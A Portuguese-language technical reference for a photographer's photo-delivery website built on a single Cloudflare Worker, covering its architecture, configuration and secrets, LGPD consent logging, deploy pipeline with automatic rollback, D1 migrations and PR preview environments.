# Referência técnica — fotos.lucafchala.com

> O resumo do que o site faz está no [README](../README.md). Este arquivo é o manual
> completo: rotas, dados, deploy, segurança e o porquê de cada decisão.

Galeria pública de fotos do fotógrafo Luca F. Chala — site de **entrega** de fotos, painel administrativo, Termos de Uso com **autorização de uso de imagem** registrada (LGPD), solicitação de remoção de fotos, métricas, backup e PWA. Roda em **um único Cloudflare Worker** com **Workers KV** como banco principal e um banco **Cloudflare D1** para o registro de consentimento. Não há framework nem dependências runtime (o único build é a minificação da galeria e do painel, `npm run build:min`) — só JavaScript puro renderizando HTML no servidor.

URL de produção: <https://fotos.lucafchala.com>

> ### 👋 Voltando ao projeto depois de um tempo?
>
> Comece por **[RETOMADA.md](../RETOMADA.md)**, não por aqui. São dez minutos e
> cobre o que verificar antes de mexer, as armadilhas que já custaram horas
> nesta base, e onde olhar quando algo quebra.
>
> Esta é a **referência completa** — boa para consultar, densa demais para
> reconstruir contexto.

---

## Sumário

- [Visão geral](#visão-geral)
- [Stack e arquitetura](#stack-e-arquitetura)
- [Como rodar localmente](#como-rodar-localmente)
- [Verificação (rodar o site de verdade)](./VERIFICACAO.md)
- [Publicar uma versão (checklist, rollback, Access)](./RELEASE.md)
- [Configuração (KV, secrets, env vars)](#configuração-kv-secrets-env-vars)
- [Deploy](#deploy)
  - [Migrações do D1](#migrações-do-d1)
- [Prévia de PR (testar antes do merge)](#prévia-de-pr-testar-antes-do-merge)
- [Estrutura de arquivos](#estrutura-de-arquivos)
- [Modelo de dados (KV)](#modelo-de-dados-kv)
- [Rotas HTTP](#rotas-http)
- [Páginas públicas](#páginas-públicas)
- [Cartão de pré-visualização do link (Open Graph)](#cartão-de-pré-visualização-do-link-open-graph)
- [Painel administrativo `/dashboard`](#painel-administrativo-dashboard)
- [Sistema de solicitação de remoção (LGPD)](#sistema-de-solicitação-de-remoção-lgpd)
- [Termos de Uso e autorização de uso de imagem (LGPD)](#termos-de-uso-e-autorização-de-uso-de-imagem-lgpd)
- [Autenticação e segurança](#autenticação-e-segurança)
- [Conformidade legal (LGPD)](#conformidade-legal-lgpd)
- [Páginas dos documentos legais](#páginas-dos-documentos-legais)
- [E-mails transacionais (Resend)](#e-mails-transacionais-resend)
- [Métricas](#métricas)
- [Backup e restauração](#backup-e-restauração)
- [PWA, ícones e analytics](#pwa-ícones-e-analytics)
- [Health check e CI](#health-check-e-ci)
- [Rate limiting](#rate-limiting)
- [Convenções e detalhes do código](#convenções-e-detalhes-do-código)
- [Como o Drive vira foto na página](#como-o-drive-vira-foto-na-página)
- [Galeria própria](#galeria-própria)
- [Limitações conhecidas](#limitações-conhecidas)
- [Pendências e roadmap](#pendências-e-roadmap)

---

## Visão geral

O site tem três audiências:

1. **Visitante público** — abre `/` para ver a galeria de projetos, clica num card para abrir a página do projeto (`/<slug>`), vê descrição, fotos de capa em carrossel e um botão "Acessar fotos" que abre uma modal com o gate de acesso: verificação Turnstile (o script carrega no primeiro toque, tecla ou rolagem — ou ao abrir o portão —, não na abertura da página: era o grosso do TBT no celular) + aceite dos Termos. Só depois de passar por esse gate — validado no servidor, não no cliente — o link real do Drive é liberado (`POST /api/drive-link`). Se o gate travar de verdade (VPN ou bloqueador quebrando a verificação, ou recusa depois das tentativas automáticas), a modal oferece **um código por e-mail** como último recurso (`POST /api/drive-code`); o botão registra um clique (métrica) e abre o Drive em nova aba. Se a foto pertence a alguém que prefere remover, há um formulário de solicitação de remoção no rodapé.
2. **Cliente / contato** — abre `/suporte` para entrar em contato por WhatsApp, e-mail direto ou formulário (que envia e-mail via Resend para o admin).
3. **Admin (Luca)** — entra em `/dashboard`, autentica com senha (PBKDF2, sessão de 24h em cookie HTTP-only), gerencia eventos (CRUD), ordena, destaca um como featured, marca como "em breve", oculta da galeria, define status de produção, vê métricas de views e cliques no Drive, baixa/restaura backup JSON, troca senha e responde solicitações de remoção (cada "resolver" dispara um e-mail de confirmação ao solicitante).

Cada evento contém: slug (URL), título, descrição curta/longa, até 6 fotos de capa, link da pasta do Drive, data, créditos, link extra, status (em-edição/em-revisão/entregue/arquivado), notas privadas, flags `visible`/`comingSoon`/`pinned`, e um "banner de novas fotos" opcional com expiração configurável.

O design é totalmente dark (`#0a0a0a` base, `#f0ebe5` texto), fonte Inter servida pela própria origem (`/fonts/`, sem Google Fonts), sem JS framework — apenas vanilla. Todo HTML é gerado server-side via template strings em ES modules e enviado com `Content-Type: text/html; charset=utf-8`.

---

## Stack e arquitetura

| Camada | Tecnologia |
| --- | --- |
| Runtime | Cloudflare Workers (V8 isolates, sem Node.js) |
| Banco | Cloudflare Workers KV — namespace `FOTOS` (estado principal) + Cloudflare **D1** (`CONSENT_DB`) para o log de consentimento |
| Auth | PBKDF2-SHA256 (100k iterações) + sessão HTTP-only em KV |
| E-mail | Resend API (`https://api.resend.com/emails`) |
| Frontend | HTML/CSS/JS renderizado no Worker (só `build:min` para os scripts da galeria e do painel) |
| Dev tooling | Wrangler ≥ 4 (`npm run dev` / `npm run deploy`), Vitest (`npm test`), ESLint (`npm run lint`) — **Node ≥ 22** |
| CI/CD | GitHub Actions (`deploy.yml`: lint, tipos e testes → migrações D1 → versão sem tráfego → promoção → **smoke em produção** → reversão automática se reprovar → tag; `checks.yml`: lint, tipos, testes, cobertura, bundle dry-run) |
| Retenção | A execução das 03:00 UTC do cron (`scheduled`) apaga solicitações de remoção resolvidas > 180 dias, entre outras podas |
| Fontes | Inter variável (SIL OFL 1.1), servido pela própria origem em `/fonts/` — nenhuma fonte de terceiro |
| Imagens | Hospedadas no Google Drive, servidas via `lh3.googleusercontent.com/d/<fileId>`; as da galeria e as capas da página de projeto (6.13.0) passam pela rota `/f/` do site, com cópia no R2. A galeria e a página de projeto pedem a largura da tela (`=w800`/`=w1200`/`=w1600`, srcset + script) e WebP (`-rw`) para quem decodifica; o zoom do lightbox pede `=w2400` |
| Analytics | Cloudflare Web Analytics beacon (opcional, controlado por `CF_ANALYTICS_TOKEN`) |
| Anti-bot | Cloudflare Turnstile (modo *managed*) protege os formulários e a liberação do link do Drive |
| Consentimento | Aceite dos Termos antes do acesso ao Drive, registrado em D1 (`image_use_consent`), retenção ~5 anos |
| Monitoramento | Uptime Kuma (homelab) via heartbeat push (`KUMA_PUSH_URL`, no máximo 1/min por isolate, mais o cron), em background (`ctx.waitUntil`) |

**Sem ORM, sem JSX/React, sem bundler.** O estado principal é uma única chave KV `events` (array JSON de todos os eventos), mais chaves de sessão/contador/rate-limit/categorias. Um banco **D1** (SQLite) guarda apenas o log append-only de consentimento de uso de imagem (`image_use_consent`). As páginas HTML são strings literais geradas em runtime — fácil de ler, fácil de mudar, zero overhead de build.

O fluxo de uma requisição é:

```
Request → fetch(request, env, ctx) em src/index.js
  ↓ roteamento por path + método (cadeia de ifs)
  ↓ handler chama getEvents(env) ou outro helper
  ↓ chamada(s) a env.FOTOS.get/put/delete
  ↓ função em src/ui/*.js gera HTML
  ↓ wrapper html(content) adiciona headers de segurança
  ↓ Response
```

---

## Como rodar localmente

**Requer Node.js ≥ 22** (`engines` no `package.json`). O wrangler 4 declara
`node >= 22` e simplesmente se recusa a rodar em versões anteriores — os
workflows do CI usam a mesma versão, de propósito.

```bash
# 1. Instalar dependências de dev (wrangler, vitest, eslint)
npm install

# 2. Login no Cloudflare (uma vez por máquina)
npx wrangler login

# 3. (Só se você editou algo em docs/legal/ ou SECURITY.md)
#    Regerar o módulo com o texto dos documentos legais. A CI falha se você
#    esquecer — ver "Páginas dos documentos legais".
npm run build:legal

#    (Só se você trocou um arquivo em fonts/) Regerar o módulo das fontes.
#    A suíte reprova se o módulo divergir dos arquivos.
npm run build:fonts

#    (Só se você trocou um arquivo em vendor/) Regerar o módulo das
#    bibliotecas vendorizadas — mesmo contrato das fontes.
npm run build:vendor
npm run build:icons     # só quando src/content/icon-svg.js mudar

# 4. Subir o dev server
npm run dev
```

Antes de abrir PR:

```bash
npm test     # Vitest
npm run lint # ESLint sobre src/, tests/ e scripts/
```

O Wrangler escuta em `http://localhost:8787`. Por padrão KV, D1 e R2 são **locais** (`.wrangler/state`), vazios no começo; `--remote` usa os recursos de produção.

**Importante:** mesmo em dev, o dashboard exige uma senha. Sem a chave KV `admin_password`, defina o secret `ADMIN_PASSWORD`: no primeiro login o app salva o hash PBKDF2. Sem hash e sem secret, o login responde 503 "Painel não configurado".

Para resetar a senha em dev: `npx wrangler kv key delete admin_password --binding=FOTOS`
(a forma antiga `kv:key` com dois-pontos saiu no wrangler 4).

---

## Configuração (KV, secrets, env vars)

### `wrangler.toml`

```toml
name = "fotos"
main = "src/index.js"
compatibility_date = "2024-11-01"
account_id = "e5869d6881e992cf4681ce85583a6ab2"

[[kv_namespaces]]
binding = "FOTOS"
id = "4d2c399e77804f3a82b66e4ec0a7fa5e"

# Log de consentimento de uso de imagem. Remover este bloco torna
# env.CONSENT_DB indefinido e a gravação um no-op seguro.
[[d1_databases]]
binding = "CONSENT_DB"
database_name = "fotos-consent"
database_id = "d6bed362-4ddf-459d-a088-48b42aa11fdc"
migrations_dir = "migrations"

[triggers]
# A cada 5 min: batimento do Kuma, medição do R2, avisos de fotos novas, disparo do
# indexador de rostos, fila de fotos sumidas e IndexNow. Só às 03:00 UTC: cron:last,
# podas, varredura do R2, índices vencidos, faxina das ocultas e a cópia do dia. Às 12:00 UTC (9h em
# São Paulo): o lembrete dos pedidos de remoção parados.
crons = ["*/5 * * * *"]
```

Não há `[env.*]`: o antigo `[env.preview]` criava um Worker `fotos-preview` com o **mesmo KV de produção** e sem D1, e saiu (#166). A versão que o deploy sobe sem tráfego (seção abaixo) roda com os dados de produção.

Desde a v2.0 há um bloco **`[previews]`**: a configuração das [prévias de PR](#prévia-de-pr-testar-antes-do-merge), com KV e D1 **próprios** (`fotos-previa`, `fotos-consent-previa`) e a variável `AMBIENTE = "previa"`. `tests/wrangler-ambientes.test.js` recusa qualquer `[env.*]` ou `[previews]` que aponte para o KV ou o D1 de produção, e recusa `AMBIENTE` fora do bloco de prévias.

O binding `FOTOS` é referenciado em todo o código como `env.FOTOS`. Para fork pessoal: crie um KV namespace novo (`npx wrangler kv namespace create FOTOS`) e troque o `id`.

### Variáveis de ambiente / secrets

Definir via `npx wrangler secret put <NAME>` (ficam criptografados no Cloudflare).

| Nome | Obrigatório? | Para que serve |
| --- | --- | --- |
| `RESEND_API_KEY` | Não (sem ela, e-mails são pulados silenciosamente) | API key do Resend para enviar notificações de remoção, confirmações, formulário de suporte e o **código de acesso por e-mail** do gate do Drive — sem ela, `/api/drive-code` responde 503 e o código não é oferecido como saída |
| `ADMIN_EMAIL` | Necessário se `RESEND_API_KEY` definido | Destinatário das notificações de admin (remoções, suporte) |
| `CF_ANALYTICS_TOKEN` | Não | Código do Cloudflare Web Analytics. Quando presente, o script `beacon.min.js` é injetado nas páginas públicas. **É público (vai no HTML): nunca pôr aqui um token de API** |
| `ADMIN_PASSWORD` | Apenas em deploy novo / KV zerado | Semeia a senha do dashboard quando `admin_password` não existe no KV. **Não há mais setup público de primeira execução** — sem KV e sem este secret, o login fica bloqueado |
| `TURNSTILE_SECRET_KEY` | Sim (fail-closed) | Verificação Turnstile do formulário de suporte e remoção de fotos. Se ausente, esses formulários são bloqueados |
| `SIGNING_SECRET` | **Sim, na prática** | Assina o nonce de página do `/api/drive-link`, o token dos formulários públicos e o token do código por e-mail (HMAC-SHA256, sem estado). Sem ele, o código por e-mail fica indisponível (503) — nunca aberto. Ver o aviso abaixo |
| `GOOGLE_DRIVE_API_KEY` | Não | Chave de API do Google Cloud, **restrita à Drive API**, para a [galeria própria](#galeria-própria): lista a pasta do projeto e busca o original no download "tamanho máximo". Sem ela, `/galeria/<slug>` mostra o passo a passo para criar, e nada mais muda. Só é usada no servidor — nunca sai na página nem no download |
| `GOOGLE_OAUTH_CLIENT_ID`, `GOOGLE_OAUTH_CLIENT_SECRET`, `GOOGLE_OAUTH_REFRESH_TOKEN` | Não | A credencial OAuth da conta dona do álbum, para o **envio de fotos pelo site** (v4.0.0): grava na pasta de envio do evento no Drive. As três juntas e um `SIGNING_SECRET` válido; sem elas o envio fica desligado e "Mandar suas fotos" abre o Drive, como antes. Passo a passo (inclui publicar o app do OAuth "Em produção", senão o token vence em 7 dias) em [`docs/ENVIO.md`](./ENVIO.md). **Não vão para a prévia de PR.** |
| `KUMA_PUSH_URL` | Não | URL de push do Uptime Kuma (`https://<host>/api/push/<token>`), para o heartbeat de disponibilidade. Sem ela o heartbeat não acontece e nada mais muda. **É uma credencial**: o token do monitor está embutido na URL, e quem o tem consegue manter um monitor verde sobre um serviço caído — por isso ela não mora no código, que é público |

Não são segredos e moram em `[vars]` do `wrangler.toml`, cada uma com o porquê ao lado: `WORKERS_PLANO`, `INDEXNOW`, `R2_LIMITE_GB` e `CAPAS_NO_SITE` (`"0"` volta as capas da página do projeto para o lh3; ausente ou outro valor, ligado).

> ### ⚠️ `SIGNING_SECRET` falha **aberto**, não fechado
>
> Ao contrário dos demais, a ausência deste secret **não quebra nada**: o nonce
> de página e o token de formulário simplesmente deixam de ser exigidos, e o
> site continua servindo como se estivesse protegido.
>
> A escolha é deliberada. Um secret faltando é erro de configuração de deploy, e
> falhar fechado aqui significaria "ninguém baixa foto nenhuma" — uma
> indisponibilidade total causada por uma camada *adicional*, empilhada sobre
> defesas que continuam de pé (Turnstile fail-closed, rate limit, consentimento).
> O contrapeso é nunca ser silencioso: `auditSite()` acusa a falta, e ela aparece
> em `/api/healthz` e no painel de status até alguém rodar:
>
> ```bash
> # Gere um valor forte em vez de inventar um — 32 caracteres é o PISO:
> openssl rand -base64 48 | npx wrangler secret put SIGNING_SECRET
> ```
>
> Trocar o secret invalida os tokens em voo — o visitante recarrega a página e o
> cliente já trata isso sozinho. É o comportamento desejado numa rotação.
>
> #### "Criei o secret" não é o mesmo que "o secret está configurado"
>
> `wrangler secret put` aceita **valor vazio sem reclamar**. O secret passa a
> existir no painel da Cloudflare, a pessoa risca o item da lista, e nada está
> protegido. Por isso `signingSecretProblem()` — a **única** função que decide o
> assunto — recusa três estados, e o `/api/healthz` diz qual deles é o caso:
>
> | Valor | O que o `/api/healthz` diz | Por quê |
> | --- | --- | --- |
> | binding ausente | `NÃO EXISTE neste Worker` | Não chegou — provavelmente salvo em outro Worker da conta (confira o nome `fotos` no topo da página do painel) |
> | vazio | `EXISTE neste Worker, mas o valor está VAZIO` | O nome está lá e o valor não; recriar colando o valor |
> | só espaço / `\n` | `EXISTE, mas só contém espaço em branco (N)` | Seria *truthy* em JS e viraria chave HMAC de verdade, com o painel dizendo que está tudo certo — o **falso verde** |
> | < 32 caracteres | `curto demais (N de 32)` | Cai numa varredura offline a partir de um único token assinado; daí em diante dá para forjar nonce e token de formulário |
>
> **Cada estado tem uma mensagem própria de propósito.** A primeira versão dizia
> `ausente ou vazio` para os dois primeiros, e isso custou um ciclo inteiro de
> investigação em produção: o secret aparecia na lista do painel, o site lia
> vazio, e a mensagem não dizia qual dos dois era — sendo que eles pedem ações
> opostas (criar vs. recriar). O agravante: **o painel da Cloudflare não mostra
> o valor de um secret**, então esta mensagem é a *única* coisa capaz de
> distingui-los. Não existe segunda fonte para consultar.
>
> O valor passa por `trim()` antes de virar chave, para que um newline colado por
> acidente não gere uma chave diferente da que você acha que configurou.
>
> O relatório do painel lê **da mesma função** que decide se a chave é usada.
> Antes eram duas perguntas separadas (`!!env.SIGNING_SECRET` de um lado,
> `signingSecret()` do outro) sobre o mesmo fato — e duas opiniões sobre um fato
> só divergem no dia em que uma muda, com o painel ficando verde sobre um segredo
> que o código de assinatura recusa.

Variáveis lidas como `env.<NOME>` dentro de `fetch(request, env, ctx)`.

### Banco D1 — log de consentimento (`CONSENT_DB`)

O aceite dos Termos / autorização de uso de imagem é gravado num banco **Cloudflare D1** (free tier). O binding já está em `wrangler.toml`. Sem ele, `env.CONSENT_DB` é `undefined` e o registro de consentimento vira **no-op seguro** (o resto do site funciona normalmente). Para ativar:

```bash
# 1. cria o banco (imprime o database_id)
npx wrangler d1 create fotos-consent
# 2. cole o id no bloco [[d1_databases]] (binding = "CONSENT_DB") do wrangler.toml
# 3. aplica as migrações
node scripts/d1-migrate.mjs fotos-consent migrations
```

As migrações (nove) vivem em `migrations/`. Retenção: o cron diário apaga linhas com mais de ~5 anos (`CONSENT_RETENTION_DAYS`, em `src/consentimento.js`).

### Turnstile

Use o widget no modo **managed** (painel da Cloudflare) para verificação sem atrito (sem desafio visível na maioria dos acessos). O `TURNSTILE_SECRET_KEY` é verificado server-side em `/api/drive-link` (fail-closed — sem ele, o link do Drive nunca é liberado), no formulário de remoção, no suporte e no **login do painel** — lá, token recusado barra a entrada, mas Turnstile *indisponível* (secret ausente, siteverify fora do ar) deixa entrar só com senha e rate limit e registra no `/api/healthz`, para uma queda da Cloudflare não trancar o dono fora do painel (ver `SECURITY.md`).

O modo do widget (*Managed*, *Non-interactive* ou *Invisible*) mora no painel, não no repositório. Por isso os textos legais (`/privacidade`, `LEGAL.md`, `docs/legal/transferencia-internacional.md`) dizem o que é verdade em **qualquer** modo — automático na maior parte dos acessos, **pode** pedir uma confirmação — e não prometem invisibilidade (#165; `tests/textos-turnstile.test.js` recusa a promessa). No código: o `/suporte` e o login do painel renderizam o widget com a aparência padrão, à vista no formulário; o portão do Drive e o pedido de remoção usam `appearance: 'interaction-only'`, que só aparece se a Cloudflare pedir interação.

---

## Monitoramento (Uptime Kuma)

Fotos envia um **heartbeat** para Uptime Kuma (rodando no homelab), no máximo 1/min por isolate e também pelo cron, permitindo que o status dashboard (`status.lucafchala.com`) veja que fotos está up.

```
fetch(KUMA_PUSH_URL + '?status=up&msg=OK')   // secret
  └─ Executa em background com ctx.waitUntil
  └─ Timeout 5s, falhas logadas (não afeta resposta do visitante)
```

O heartbeat:
- ✅ Usa o mesmo endpoint que monitorar de fora teria (Kuma push)
- ✅ Zero overhead: corre em paralelo, não bloqueia

**No status dashboard:** A página checa se `homelab.lucafchala.com` está acessível (verificando a Tunnel), sinaliza Kuma como up/degraded/down baseado nisso, e emite alertas se o homelab ficar offline.

---

## Deploy

**Merge na `main` é deploy**, então a verificação de uma mudança acontece
**antes do merge**, na [prévia do PR](#prévia-de-pr-testar-antes-do-merge).
Depois dele, o `deploy.yml` sobe a versão **sem tráfego**, promove a mesma
versão e confere produção com o smoke; se o smoke reprovar, o workflow
**reverte sozinho** para a versão anterior. A exposição de uma versão ruim é de
segundos, não zero — não existe smoke antes da promoção (ver "Por que não há
smoke antes da promoção", abaixo).

### 1. Automático (push na `main`)

`.github/workflows/deploy.yml`:

| # | Etapa | O que garante |
| --- | --- | --- |
| 0 | Job `duplicado`: o mesmo commit já teve execução por `push`? | Um push publica uma vez só. Se o GitHub entregar o mesmo push duas vezes, a segunda execução pula o deploy inteiro (#186). Falha aberta: se a API não responder, o deploy segue, com aviso |
| 1 | `npm ci` + versão do wrangler derivada de `node_modules` | A produção sobe pela versão que os testes usaram |
| 2 | `lint` + `typecheck` + `test` | Verificação completa, não só `npm test` — os dois primeiros já pegaram defeito que a suíte não pega |
| 2b | Conferência do `version_id` (só no rollback manual) e, adiante, "Aplicar os crons do wrangler.toml" | O que se promove é uma versão válida; os crons valem |
| 3 | `scripts/d1-migrate.mjs` | Schema existe antes de o código novo servir qualquer requisição — e **para o deploy** se não existir |
| 4 | `versions upload --tag <sha>` | Publica a versão **sem rotear tráfego** |
| 5 | `versions deploy <id>@100` | Promove **a versão enviada** — não uma recompilação |
| 6 | Espera por sinal (`healthz` 200), não por relógio | Substitui o `sleep 20`, que era chute nos dois sentidos |
| 7 | `scripts/smoke.sh <produção>` | Confirma a promoção — e **reprovar dispara `wrangler rollback` automático** |
| 8 | `git tag deploy-<data>-<sha>` | Rollback vira um SHA conhecido, sem depender de alguém lembrar |
| 9 | GitHub Release na mesma tag, com changelog automático | Registro navegável (aba **Releases**), sem curadoria manual — `continue-on-error`, mas nunca silencioso: falha vira `::warning::` no resumo, e não afeta o deploy (que já publicou e passou no smoke) |

O resumo do job (aba **Actions** → run → topo) responde "o que foi para
produção e passou?" sem abrir log de step nenhum: commit, ID da versão, se foi
promovida, migrações, resultado do smoke de produção, reversão, tag e Release.

#### Por que não há smoke antes da promoção

O pipeline estreou no merge do PR #108 com um portão: o smoke rodava contra a
URL de preview da versão recém-enviada, antes de ela receber tráfego. Essa URL
**nunca veio** (#179). Nas três execuções reais, `versions upload` voltou com
`metadata.has_preview = false` (decidido pelo servidor, sem flag que mude),
`previews_enabled` estava `true`, e a URL derivada do ID respondeu **404**
durante ~60 s. A causa provável é este Worker usar Durable Objects, que a
Cloudflare não serve em Preview URLs de versão.

O portão virou "oportunista" (promovia sem verificar quando a URL não vinha) e
passou a custar ~60 s de espera, um passo que mexia na configuração do Worker
pela API e um resumo que dizia "indisponível" em todo deploy. Saiu no commit
`1e5b5b2`: ficaram `versions upload` sem tráfego, promoção, smoke de produção e
reversão automática.

**Por que não `wrangler preview` no lugar.** Ele funciona com Durable Objects,
mas sobe **outro artefato**: os bindings de `[previews]`, `AMBIENTE = "previa"`,
Turnstile de teste e KV/D1 próprios. O smoke de produção reprovaria nele por
desenho e, se passasse, não provaria nada sobre a versão que vai receber
tráfego. Servir de portão exigiria um smoke próprio de prévia e segredos
`PREVIA_*` no GitHub.

**O que cobre o trabalho do portão hoje:**

| Antes da promoção | Depois dela |
| --- | --- |
| A [prévia do PR](#prévia-de-pr-testar-antes-do-merge), publicada pelo Workers Builds: ali se confere o que o smoke não confere (painel, fluxos com e-mail, galeria) | Smoke de produção e [reversão automática](#reversão-automática) |

É mais fraco que um smoke antes de promover: a prévia é conferida por gente,
não pelo CI, e a versão ruim fica no ar por alguns segundos até a reversão.

#### Migração de D1 que falhava sem ninguém ver

`d1 migrations apply` falhava com `duplicate column name: access_type` **em todo
deploy desde 09/08**, engolido por um `continue-on-error`. Eram duas colunas já
aplicadas fora do livro-razão: não houve perda de registro de consentimento, só
o livro-razão desatualizado. Detalhe em [Migrações do D1](#migrações-do-d1).

#### Reversão automática

Quando o smoke de produção reprova, o workflow chama `wrangler rollback` para a
versão que estava servindo (anotada **antes** da promoção) e só então falha o
job. E não considera o trabalho feito ao reverter: espera o `healthz` voltar a
200, porque uma reversão que não restaura é indistinguível de nenhuma reversão.

Os quatro desfechos, todos exercitados sob `bash -e` com a rede dublada:

| Caso | Resultado |
| --- | --- |
| Reversão limpa | `🔙 revertido` no resumo; job vermelho; o commit **não** está em produção |
| Sem ID anotado | Reverte no modo implícito do wrangler; idem |
| O `rollback` falha | `🚨` no resumo + instrução explícita de ação manual |
| Reverteu mas o site não voltou | `🚨` + "confira o site à mão" |

A tag de release só nasce quando o smoke de produção **passa** — senão o
repositório ganharia uma `deploy-…` apontando para um commit revertido. A
GitHub Release depende da mesma tag (via `steps.tag.outputs.tag`), então herda
a mesma garantia sem repetir a condição.

### Migrações do D1

`scripts/d1-migrate.mjs` substituiu a chamada direta ao
`wrangler d1 migrations apply`, por um motivo concreto.

Cada migração é enviada como *o conteúdo do arquivo* seguido do
`INSERT INTO d1_migrations`, tudo numa requisição — e o `/query` do D1 não é
transacional entre comandos. Uma execução que aplique o primeiro `ALTER TABLE`
e morra no segundo deixa a coluna no banco e **nada** no livro-razão. A partir
daí toda tentativa recomeça do primeiro `ALTER` e morre nele.

O custo não é o vermelho no log. É que `migrations apply` processa os arquivos
em ordem e para no primeiro erro: com a `0002` travada, uma `0003` nunca seria
aplicada — a próxima mudança de esquema entraria em produção sem o esquema, e o
sintoma apareceria num `INSERT`, em runtime.

O script **retoma** a migração em vez de repeti-la. Para cada comando
pendente ele pergunta ao banco se aquele efeito já existe
(`SELECT t."coluna" FROM "tabela" t LIMIT 0` dá erro se, e somente se, a coluna
faltar), executa só o que falta — o comando original do arquivo, não um SQL
inventado — e só então registra o arquivo. Comando cujo efeito ele não saiba
verificar (`DROP`, `RENAME`, `UPDATE`, gatilho, view) faz o script **parar** e
dizer qual é: marcar como aplicada uma migração que não foi seria pior que o
problema original. A classificação é testada em `tests/d1-migrate.test.js`,
inclusive contra as migrações reais do repositório.

E o desfecho deixou de ser binário:

| Saída | Situação | Efeito no deploy |
| --- | --- | --- |
| `0` | Esquema no lugar | Segue |
| `75` | Indeterminado (rede, API, credencial) | Segue **com aviso** — entregar foto não pode depender do log de consentimento |
| `1` | Esquema quebrado ou irrecuperável | **Para**, antes de qualquer promoção |

O caso `1` é o que o `continue-on-error` escondia: promover código que grava
consentimento numa tabela sem as colunas perde, em silêncio, a prova de
autorização de uso de imagem.

### 2. Rodar o smoke você mesmo, antes de empurrar

É a parte que mais muda o dia a dia: o smoke deixou de viver dentro do YAML.

```bash
npx wrangler dev          # num terminal
npm run smoke:local       # no outro — ~50 checagens contra o Worker de verdade
```

Mesma suíte, mesmos números, mesma saída que o CI usa. Também dá para apontar
para qualquer alvo:

```bash
npm run smoke -- https://<alguma-versao>.workers.dev --expect-configured
```

`--expect-configured` liga as checagens que dependem de secret (Turnstile,
Resend, `ADMIN_EMAIL`, `SIGNING_SECRET`, `/dashboard` respondendo 200). Sem ele,
o `wrangler dev` local passa limpo — lá não há secret nenhum, e isso é correto,
não falha.

E o empacotamento, sem credencial nenhuma:

```bash
npm run predeploy:check   # compila o bundle e resolve os bindings
```

Esse mesmo comando roda em **todo PR** (`checks.yml`), então `wrangler.toml`
quebrado ou binding removido reprovam antes do merge — antes, o `deploy.yml`
era o primeiro lugar onde um erro de empacotamento aparecia, e ele só roda
depois.

### 3. Manual, pelo GitHub (funciona do celular)

**Actions** → **Deploy** → **Run workflow**. Três entradas:

- **`promote`** (padrão ligado). Desligue para **só publicar**: a versão sobe e
  **não** recebe tráfego nem smoke. O resumo imprime o `version_id` para
  promover depois.
- **`version_id`**. Promove uma versão **já existente**, pulando build e upload
  — é o rollback: segundos, sem recompilar e sem mexer no Git. Tem de ser o ID
  inteiro (UUID, como `0e65efc8-c701-47b1-9b50-21108d826fce`); qualquer outra
  coisa para o workflow antes de tocar em produção.
- **`unversioned`**. Publica com `wrangler deploy`, **sem** passar por versão sem tráfego (o smoke de produção e a reversão automática continuam).
  Existe por um motivo só: `versions upload` não aplica migração de Durable
  Object (a API recusa com o código **10211**). Enquanto `[[migrations]]` tiver
  só a `v1` já aplicada, nunca é necessário. Quando entrar uma `v2`, o workflow
  falha no upload com a mensagem explicando — falhar alto é melhor que pular a
  verificação em silêncio.

### 4. Manual, pela linha de comando

```bash
npx wrangler deploy
```

Atalho de emergência. Pula suíte, migrações, smoke e reversão automática —
publica o que estiver na sua árvore, inclusive o que você esqueceu de commitar.
Prefira o Actions.

### Rollback

O caminho rápido não é mais Git:

**Actions** → **Deploy** → **Run workflow** → `version_id` = a versão boa
anterior (o resumo de cada deploy imprime o ID, e `npx wrangler versions list`
lista todas). Promove em segundos, sem recompilar.

Depois, para `main` e produção não ficarem divergentes, faça o revert no Git:

```bash
git revert <sha-ruim> && git push origin main
```

Duas coisas que o revert de código **não** desfaz:

- **Migrações D1 aplicadas.** Aditivas e idempotentes hoje; uma migração
  destrutiva futura exigiria plano próprio.
- **Dados já gravados** em KV/D1 pelo código novo. Continuam lá.

---

## Prévia de PR (testar antes do merge)

Desde a v2.0, **cada PR ganha um site de prévia**: o mesmo código, a mesma configuração e o mesmo runtime de produção (Cloudflare **Worker Previews**), com **dados próprios**. É ali que se testa uma mudança como o público vai vê-la — antes do merge, que é o deploy. O endereço sai num comentário do Workers Builds no próprio PR e é fixo por branch (cada push atualiza a mesma URL).

**O que muda na prévia** (só nela — tudo ligado por `AMBIENTE = "previa"`, que existe apenas no bloco `[previews]` do `wrangler.toml`; o código está em `src/previa.js`):

- **Dados próprios:** KV `fotos-previa`, D1 `fotos-consent-previa` (mesmo esquema de produção) e Durable Objects que a Cloudflare cria **por prévia** (contadores e rate limit começam do zero). Nada do que se faz na prévia toca o site real.
- **Faixa amarela "PRÉVIA"** no topo de toda página e `X-Robots-Tag: noindex` em toda resposta (e um `robots.txt` que fecha tudo). A prévia é **pública para quem tiver o link** — não compartilhe o endereço com participantes: quem passasse pelo portão do Drive ali teria o aceite registrado só no D1 da prévia.
- **Turnstile de teste.** As chaves de teste da Cloudflare, e o servidor verifica com o segredo de teste correspondente; o comportamento (passa, pede a caixa, bloqueia…) se escolhe no menu **Testes** da faixa — ver [abaixo](#o-menu-testes-da-faixa).
- **Menu "Testes" na faixa:** simulações (e-mail, portão lotado, banco fora, Drive, rede lenta) e ações (métricas de exemplo, zerar limites) para testar cada salvaguarda sem esperar ela acontecer — ver [O menu "Testes" da faixa](#o-menu-testes-da-faixa).
- **E-mail sai de verdade, com "[PRÉVIA]" no assunto** — dá para testar os fluxos inteiros. Heartbeat do Kuma e Web Analytics ficam **desligados** na prévia mesmo que esses segredos sejam copiados (uma prévia batendo o monitor manteria verde um site de produção caído).
- **Restaurar backup na prévia não traz os pedidos de remoção nem o registro de consentimento** (dados pessoais de terceiros — e resolver um pedido ali mandaria e-mail para uma pessoa real). Para testar pedidos, faça um pela própria prévia.
- **Cron não roda** em prévia (é regra da plataforma).

### Ligar (uma vez, no painel da Cloudflare)

O KV e o D1 da prévia já existem (criados junto com a v2.0, e o esquema do D1 já está aplicado). São três passos que só o dono faz. O 1 foi feito em 12/10/2026; o 2 ainda não pegou — em 17/10 o build ainda rodava `npx wrangler preview`, sem variáveis de build (o formulário não tinha sido salvo; ver "Para conferir se pegou", abaixo):

1. **Trocar o Workers Builds para Worker Previews.** *Workers & Pages → fotos → Settings → Builds*: no aviso **"Set up Worker Previews"**, *Set up*. O comando de prévia passa a ser `npx wrangler preview`. A troca é de mão única e vale só para os builds de PR — produção continua saindo pelo `deploy.yml`, sem mudança nenhuma.
